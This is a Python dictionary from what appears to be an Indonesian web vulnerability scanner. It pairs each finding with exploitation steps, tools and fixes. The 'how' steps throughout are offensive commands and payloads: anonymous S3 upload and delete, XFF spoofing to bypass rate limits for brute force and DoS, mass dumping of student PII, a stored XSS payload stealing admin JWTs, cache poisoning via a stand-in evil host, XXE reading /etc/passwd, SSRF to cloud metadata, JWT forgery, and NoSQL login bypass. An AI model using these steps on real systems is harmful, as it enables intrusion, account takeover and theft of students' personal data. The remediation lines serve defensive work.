EXTRA_GUIDES = {
    "Bucket S3 anonim (list/upload/delete)": {
        "how": [
            "1. List semua objek: curl 'https://s3-host/bucket?list-type=2&max-keys=1000'",
            "2. Upload: curl -X PUT -H 'Content-Type: text/html' --data-binary @evil.html https://s3-host/bucket/x.html",
            "3. HTML di origin resmi -> phishing/skimmer di subdomain sendiri (CORS * memudahkan).",
            "4. Hapus aset: curl -X DELETE https://s3-host/bucket/path/file.webp -> gambar 404.",
            "5. Cek .env/backup yang ikut tersimpan di bucket.",
        ],
        "tool": "curl / S3Scanner / lazys3",
        "fix": "Aktifkan Public Access Block; bucket policy hanya role terbatas; matikan akses anonymous.",
    },
    "Rate-limit di-bypass via X-Forwarded-For": {
        "how": [
            "1. Bukti: curl -H 'X-Forwarded-For: 10.0.0.N' -D - target/api/me | grep -i ratelimit (counter reset tiap IP palsu).",
            "2. Brute-force login tanpa batas: loop XFF unik + ffuf/hydra dengan header sama.",
            "3. DoS bcrypt: puluhan request paralel per XFF -> CPU target penuh.",
        ],
        "tool": "ffuf / hydra / burp",
        "fix": "Rate-limit dari IP asli (trusted proxy) + kunci per akun, bukan header XFF.",
    },
    "User enumeration via timing": {
        "how": [
            "1. Ukur POST /api/auth/login: email ada ~1s (bcrypt) vs tidak ada ~0.2s.",
            "2. Kumpulkan email valid (admin@, spmb@) -> bahan brute-force.",
            "3. Lanjut brute dengan wordlist pola sekolah (nama, tahun, tahun lahir).",
        ],
        "tool": "bash loop / burp timing",
        "fix": "Jalankan bcrypt meski user tidak ada (dummy hash) + pesan error generik.",
    },
    "PII publik tanpa auth": {
        "how": [
            "1. curl target/api/graduation/check?nis=12345 -> NISN, nama, nilai terekspos.",
            "2. curl target/api/talenta | jq '.[].nisn' -> dump massal.",
            "3. Enumerasi id -> seluruh database siswa (pelanggaran UU PDP).",
        ],
        "tool": "curl / jq",
        "fix": "Auth+authz per record; jangan keluarkan PII di endpoint publik.",
    },
    "Stored XSS": {
        "how": [
            "1. Payload di field content: <img src=x onerror=alert(document.domain)>.",
            "2. Render via dangerouslySetInnerHTML/tiptap -> JS jalan di origin target.",
            "3. Eksploitasi: curi localStorage JWT admin -> Authorization: Bearer TOKEN.",
            "4. Tanpa CSP -> tanpa backstop; auto-POST ke /api/admin saat admin buka berita.",
        ],
        "tool": "browser / burp",
        "fix": "Sanitasi HTML (DOMPurify); output encoding; CSP nonce.",
    },
    "Endpoint mutator publik tanpa auth": {
        "how": [
            "1. Inflate: seq 100 | xargs -P30 curl -X POST -H 'X-Forwarded-For: 60.60.{}.1' target/api/...",
            "2. Spam antrean moderasi -> admin kehilangan fokus; DoS queue.",
            "3. Kalau menerima field ekstra -> uji mass assignment (role/approved).",
        ],
        "tool": "curl / xargs",
        "fix": "Auth wajib + rate-limit server-side per IP+device + dedupe.",
    },
    "Mass assignment": {
        "how": [
            "1. Tambah field asing: {\"avatar\":\"https://evil/x.png\",\"is_admin\":true}.",
            "2. GET ulkan: jika tersimpan -> attacker mengisi field tak didefinisikan.",
            "3. Eskalasi: role/admin, price, approved -> privilege escalation.",
        ],
        "tool": "curl / burp",
        "fix": "Whitelist field yang diikat (DTO/serializer).",
    },
    "Data publik mudah di-dump": {
        "how": [
            "1. for ep in news teachers loker talenta; do curl target/api/$ep -o $ep.json; done",
            "2. Analisis relasi -> temukan endpoint terproteksi yang mirip.",
        ],
        "tool": "curl / jq",
        "fix": "Paginasi + auth untuk data sensitif.",
    },
    "Fitur rusak (endpoint 500)": {
        "how": [
            "1. Respons 500 sering membawa stack trace (lihat 'Error & versi bocor').",
            "2. Input yang memicu 500 -> kandidat injeksi/DoS.",
        ],
        "tool": "curl",
        "fix": "Error handling generik; jangan 500 ke publik.",
    },
    "Error & versi bocor": {
        "how": [
            "1. curl -H 'Accept: application/json' target/api/nonexistent -> stack / framework name.",
            "2. Server header (nginx 1.18.0) -> searchsploit versi tsb.",
        ],
        "tool": "curl / searchsploit",
        "fix": "server_tokens Off; custom error page; tanpa stack di produksi.",
    },
    "JWT disimpan di localStorage": {
        "how": [
            "1. Setiap XSS = token langsung dicuri: localStorage.getItem('token').",
            "2. Token tanpa rotasi setelah logout -> token lama valid selamanya.",
            "3. Pasangkan dengan temuan Stored XSS/XSS reflected di laporan ini.",
        ],
        "tool": "browser console",
        "fix": "Token di HttpOnly cookie + revocation server-side.",
    },
}
# ---- modul crypto / race / cache / cve / smuggling / oob ----
def _g(how, tool, fix):
    return {"how": how, "tool": tool, "fix": fix}


_NEW = {
    "Cipher EXPORT (40-bit)": _g(
        ["1. openssl s_client -connect host:443 -cipher 'EXPORT:@SECLEVEL=0' (atau nmap --script ssl-enum-ciphers).",
         "2. Cipher 40-bit bisa dipecah; downgrade memungkinkan MITM.",
         "3. Paksa klien ke cipher lemah untuk membaca trafik."],
        "openssl / nmap / testssl.sh", "Nonaktifkan cipher EXPORT/lemah; TLS 1.2+ saja."),
    "Cipher RC4 (broken)": _g(
        ["1. testssl.sh --vulnerable target", "2. RC4 bias dapat dipakai memulihkan plaintext berulang."],
        "testssl.sh / openssl", "Nonaktifkan RC4."),
    "Cipher 3DES (SWEET32, birthday)": _g(
        ["1. testssl.sh / nmap ssl-enum-ciphers", "2. SWEET32: blok 64-bit, banyak data -> collision."],
        "testssl.sh", "Nonaktifkan 3DES."),
    "Cipher NULL (tanpa enkripsi)": _g(["1. openssl s_client -cipher NULL", "2. Trafik plaintext bisa disadap."],
                                      "openssl", "Nonaktifkan NULL cipher."),
    "Cipher anonim (tanpa autentikasi)": _g(["1. openssl s_client -cipher aNULL", "2. MITM tanpa sertifikat."],
                                            "openssl", "Nonaktifkan aNULL/ADH."),
    "Cipher berbasis MD5": _g(["1. openssl s_client -cipher MD5", "2. MAC/hash MD5 lemah."],
                              "openssl", "Gunakan cipher AEAD (GCM/ChaCha20)."),
    "Cipher DES (56-bit)": _g(["1. openssl s_client -cipher DES", "2. DES dapat di-brute force."],
                              "openssl", "Nonaktifkan DES."),
    "Cipher PSK": _g(["1. Cek apakah PSK terbuka tanpa identitas.", "2. Bila ya, autentikasi lemah."],
                     "openssl", "Batasi PSK ke jaringan internal."),
    "TLS 1.0 masih aktif (deprecated)": _g(["1. openssl s_client -tls1 -connect host:443",
                                            "2. Banyak serangan downgrade (BEAST/POODLE varian)."],
                                           "openssl / testssl.sh", "Nonaktifkan TLS 1.0/1.1."),
    "TLS 1.1 masih aktif (deprecated)": _g(["1. openssl s_client -tls1_1 -connect host:443"],
                                           "openssl", "Nonaktifkan TLS 1.1."),
    "TLS 1.3 tidak tersedia": _g(["1. openssl s_client -tls1_3 -connect host:443 -> gagal"],
                                 "openssl", "Aktifkan TLS 1.3."),
    "Sertifikat: kunci RSA lemah": _g(["1. openssl x509 -text | grep 'Public-Key'",
                                       "2. RSA <2048 bisa difaktorkan (RSA-512/1024 sudah pecah)."],
                                      "openssl", "Gunakan RSA 2048+/ECDSA P-256."),
    "Sertifikat: tanda tangan SHA-1": _g(["1. openssl x509 -text | grep 'Signature Algorithm'",
                                          "2. SHA-1 collision (SHAttered) memungkinkan sertifikat palsu."],
                                         "openssl", "Terbitkan ulang dengan SHA-256."),
    "Sertifikat: tanda tangan MD5": _g(["1. openssl x509 -text | grep 'Signature Algorithm'"],
                                       "openssl", "Terbitkan ulang dengan SHA-256."),
    "Sertifikat self-signed": _g(["1. openssl s_client -connect host:443 | openssl x509 -noout -issuer -subject",
                                  "2. Klien tak bisa memverifikasi -> MITM mudah bila di-bypass."],
                                 "openssl", "Gunakan CA publik/internal tepercaya."),
    "Sertifikat kedaluwarsa": _g(["1. openssl s_client -connect host:443 | openssl x509 -noout -dates"],
                                 "openssl", "Perpanjang sertifikat + monitoring expiry."),
    "Sertifikat: SAN tidak cocok": _g(["1. openssl x509 -text | grep DNS:", "2. Nama host tidak ada di SAN."],
                                      "openssl", "Terbitkan sertifikat dengan SAN yang benar."),
    "Sertifikat tanpa SAN": _g(["1. openssl x509 -text | grep -c 'Subject Alternative Name'"],
                               "openssl", "Tambahkan SAN."),
    "Hash lemah dipakai di klien (MD5/SHA-1)": _g(
        ["1. Cari di bundle: md5(, sha1(, CryptoJS.MD5.", "2. Hash lemah untuk password/integrity bisa dipecah."],
        "grep / browser devtools", "Gunakan SHA-256/argon2/bcrypt."),
    "Random tidak aman (Math.random) untuk nilai sensitif": _g(
        ["1. Math.random bukan CSPRNG.", "2. Prediksi token/OTP dari beberapa sampel."],
        "browser console", "Gunakan crypto.getRandomValues()."),
    "CVE kandidat untuk komponen terdeteksi": _g(
        ["1. Verifikasi versi persis: curl -I target | grep -i server; cek /readme.html, meta generator.",
         "2. Cari exploit: searchsploit <produk> <versi> | cek NVD (nvd.nist.gov) / GitHub PoC.",
         "3. Uji hanya bila PoC cocok dengan versi; jangan tembak exploit generik."],
        "searchsploit / nuclei / NVD", "Patch ke versi terbaru; sembunyikan versi (server_tokens off)."),
    "Race condition (kuota/saldo tidak konsisten)": _g(
        ["1. Kirim N request identik serentak: seq 20 | xargs -P20 -I{} curl -s -X POST -d '{}' target/api/claim",
         "2. Bandingkan id/kuota pada respons: bila >1 sukses -> diproses ganda.",
         "3. Teknik single-packet: kirim semua request dalam 1 koneksi (Turbo Intruder / race-the-web)."],
        "turbo-intruder / race-the-web / xargs", "Transaksi atomik + row lock (SELECT ... FOR UPDATE) + idempotency key."),
    "Race condition kandidat": _g(
        ["1. Ulangi burst beberapa kali; cari id berbeda / sisa kuota negatif.",
         "2. Verifikasi manual dengan Turbo Intruder (single-packet attack)."],
        "turbo-intruder", "Lock per akun + idempotency key."),
    "Lapisan cache terdeteksi": _g(
        ["1. Cek header X-Cache/Age/Cache-Control.", "2. Lanjut uji cache deception/poisoning."],
        "curl -I", "Kunci cache dengan tepat; jangan cache respons terautentikasi."),
    "Cache deception (data sensitif ter-cache)": _g(
        ["1. curl 'target/account/profile/x.css' dengan sesi login.",
         "2. Bila respons 200 berisi data akun + Cache-Control public -> data bisa diambil penyerang dari cache."],
        "curl / burp", "Jangan cache path dinamis; validasi ekstensi di origin; Cache-Control: private/no-store."),
    "Cache deception kandidat": _g(
        ["1. Ulangi dengan path akun nyata + ekstensi statis.", "2. Cek header cache pada respons."],
        "curl", "Cache-Control: no-store untuk respons terautentikasi."),
    "Cache poisoning kandidat (header unkeyed)": _g(
        ["1. curl -H 'X-Forwarded-Host: evil.example' target/ | grep evil",
         "2. Bila tercermin & respons di-cache -> racuni cache untuk semua pengguna."],
        "curl / burp", "Masukkan header ke cache key atau abaikan header tak tepercaya."),
    "Scheme poisoning (X-Forwarded-Scheme)": _g(
        ["1. curl -H 'X-Forwarded-Scheme: http' -I target/ -> cek Location http://"],
        "curl", "Paksa HTTPS di origin; jangan percaya X-Forwarded-Scheme."),
    "HTTP Request Smuggling kandidat (CL.TE)": _g(
        ["1. Kirim request CL+TE bertentangan lewat raw socket (lihat modul smuggling).",
         "2. Bila respons tertunda/berbeda -> front-end & back-end beda parsing.",
         "3. Verifikasi: kirim 'smuggled prefix' dan lihat pengaruhnya pada request berikutnya."],
        "burp (HTTP/1.1 desync) / smuggler.py", "Normalisasi TE/CL di front-end; tolak request ambigu; HTTP/2 end-to-end."),
    "HTTP Request Smuggling kandidat (TE.CL)": _g(
        ["1. TE chunked dengan CL kecil -> back-end membaca sisa sebagai request baru.",
         "2. Cek timing differential terhadap baseline."],
        "burp / smuggler.py", "Tolak CL+TE bersamaan; gunakan server yang konsisten."),
    "TE obfuscation diterima": _g(
        ["1. Kirim 'Transfer-Encoding : chunked' (spasi), tab, atau header ganda.",
         "2. Bila diterima sementara normal ditolak -> celah TE.TE."],
        "burp / manual", "Tolak TE tidak standar; gunakan parser ketat."),
    "Blind SSRF (callback OOB terkonfirmasi)": _g(
        ["1. Payload sudah memanggil domain OOB milikmu; bukti ada di panel interactsh.",
         "2. Naikkan dampak: arahkan ke metadata cloud (169.254.169.254) / layanan internal."],
        "interactsh / --oob", "Allowlist domain keluar; blokir IP internal; metadata v2 (token)."),
    "Blind XXE (callback OOB terkonfirmasi)": _g(
        ["1. External entity memanggil OOB -> parser XML memproses DTD eksternal.",
         "2. Eksfiltrasi file: <!ENTITY % f SYSTEM 'file:///etc/passwd'> lalu kirim via parameter entity."],
        "interactsh / --oob", "Nonaktifkan DTD eksternal (disallow-doctype-decl)."),
    "Blind XSS (callback OOB terkonfirmasi)": _g(
        ["1. Payload <script src=//oob> tersimpan; callback terjadi saat admin membuka panel.",
         "2. Ganti dengan payload pencuri cookie/token sesuai konteks."],
        "interactsh / --oob", "Encode output + CSP; sanitasi konten tersimpan."),
    "Kunci terpaksa -> data bocor": _g(
        ["1. Endpoint menerima kunci (NIS/id) tanpa auth; sweep nilai berurutan.",
         "2. Jalankan: vulnex <url> --exploit  (pilih 'Sweep varian kunci') -> dump jsonl."],
        "curl / vulnex --exploit", "Auth + authz per record; rate-limit; jangan pakai kunci sekuensial."),
    "PII publik via kunci terpaksa": _g(
        ["1. Data pribadi (NISN/NIK) terekspos via kunci yang bisa ditebak.",
         "2. Dump massal -> lihat .workdir/loot/<host>/key_enum.jsonl."],
        "vulnex --exploit", "Minimalkan field PII; auth; audit akses."),
    "Wildcard DNS terdeteksi": _g(
        ["1. Semua subdomain acak resolve -> enum subdomain perlu filter IP.",
         "2. Hati-hati false positive saat brute subdomain."],
        "dig", "Batasi wildcard; pastikan tidak menunjuk layanan tak terpakai."),
    "OpenAPI/Swagger terekspos": _g(
        ["1. Buka /openapi.json /swagger.json -> daftar endpoint + parameter.",
         "2. Umpan ke authz/injeksi: vulnex <url> --modules api,inj"],
        "curl / jq", "Batasi akses dokumen API di produksi."),
    "XML-RPC aktif (POST)": _g(
        ["1. system.listMethods -> cek pingback.ping (SSRF) & wp.getUsersBlogs (brute).",
         "2. Brute massal via multicall; pingback -> arahkan ke internal."],
        "curl / wpscan", "Nonaktifkan xmlrpc.php bila tak dipakai."),
    "REST API namespace terekspos": _g(
        ["1. GET /wp-json/ -> daftar namespace (plugin/versi).",
         "2. Cari endpoint tanpa auth & versi plugin untuk CVE."],
        "curl / wpscan", "Batasi REST API; update plugin."),
    "Versi CMS/plugin bocor (meta generator)": _g(
        ["1. meta generator -> versi persis.", "2. Petakan ke CVE (modul cve) & PoC."],
        "curl / searchsploit", "Hapus meta generator; update."),
    "Upload file berbahaya (stored)": _g(
        ["1. File diterima & disajikan (SVG/HTML) -> XSS di origin; PHP -> RCE.",
         "2. Variasi: ekstensi ganda, MIME spoof, .htaccess, polyglot."],
        "curl / burp", "Validasi ekstensi+isi, simpan di luar webroot, sajikan dengan Content-Disposition."),
    "Upload menerima ekstensi berbahaya (perlu verifikasi)": _g(
        ["1. Cek URL file yang dikembalikan; buka di browser.", "2. Bila SVG/HTML tersaji -> XSS."],
        "curl", "Whitelist ekstensi; scan isi file."),
    "NoSQL Injection (body JSON)": _g(
        ['1. Kirim {"user":{"$ne":""}} pada field login.', "2. Bypass auth / dump data."],
        "curl / burp", "Cast tipe input; tolak operator $ pada input."),
    "NoSQL Injection (query)": _g(
        ["1. ?user[$ne]=x -> operator Mongo di query.", "2. Bypass filter."],
        "curl", "Sanitasi query; gunakan validator skema."),
    "JWT forgery diterima (none)": _g(
        ["1. Ubah alg menjadi none & hapus signature.", "2. Server menerima -> forge token admin."],
        "jwt_tool / python", "Whitelist algoritma; verifikasi signature wajib."),
    "JWT forgery diterima (kid)": _g(
        ["1. kid=../../dev/null -> kunci kosong.", "2. Tanda tangani token dengan kunci yang dikendalikan."],
        "jwt_tool", "Jangan pakai kid sebagai path; whitelist kunci."),
    "JWT forgery diterima (jwk)": _g(
        ["1. Sisipkan JWK publik sendiri di header.", "2. Server memverifikasi dengan kunci penyerang."],
        "jwt_tool", "Abaikan JWK dari token; gunakan kunci server."),
    "JWT forgery diterima (strip)": _g(
        ["1. Kirim token tanpa signature.", "2. Server menerima -> bypass auth."],
        "jwt_tool", "Tolak token tanpa signature."),
    "BOLA/BAC: token admin beda hak akses": _g(
        ["1. Bandingkan akses token biasa vs admin pada endpoint sama.",
         "2. Token admin=200, token biasa=403 -> eskalasi/otorisasi rusak."],
        "curl / burp (auth matrix)", "Authz per objek & per peran di server."),
    "Mutator publik tanpa auth": _g(
        ["1. POST tanpa token -> 200/201.", "2. Spam/inflate data: seq 50 | xargs -P20 curl -X POST ..."],
        "curl / xargs", "Wajib auth + rate-limit + dedupe."),
    "Proteksi akses (N path 403)": _g(
        ["1. Banyak path 403 -> ada proteksi/WAF.", "2. Fokus bypass: header override, path case, encoding."],
        "ffuf / burp", "Pertahankan default-deny; jangan andalkan 403 saja."),
    "Soft-404 terdeteksi": _g(
        ["1. Semua path balas 200 (SPA).", "2. Bandingkan panjang/fingerprint body vs baseline 404."],
        "ffuf (--filter-size)", "Kembalikan 404 nyata untuk path tak ada."),
}
EXTRA_GUIDES.update(_NEW)
for _t in ("Cipher EXPORT (40-bit)",):
    pass

for _k in ("Bucket S3 anonim (list)", "Bucket S3 anonim (upload)", "Bucket S3 anonim (delete)"):
    EXTRA_GUIDES[_k] = EXTRA_GUIDES["Bucket S3 anonim (list/upload/delete)"]
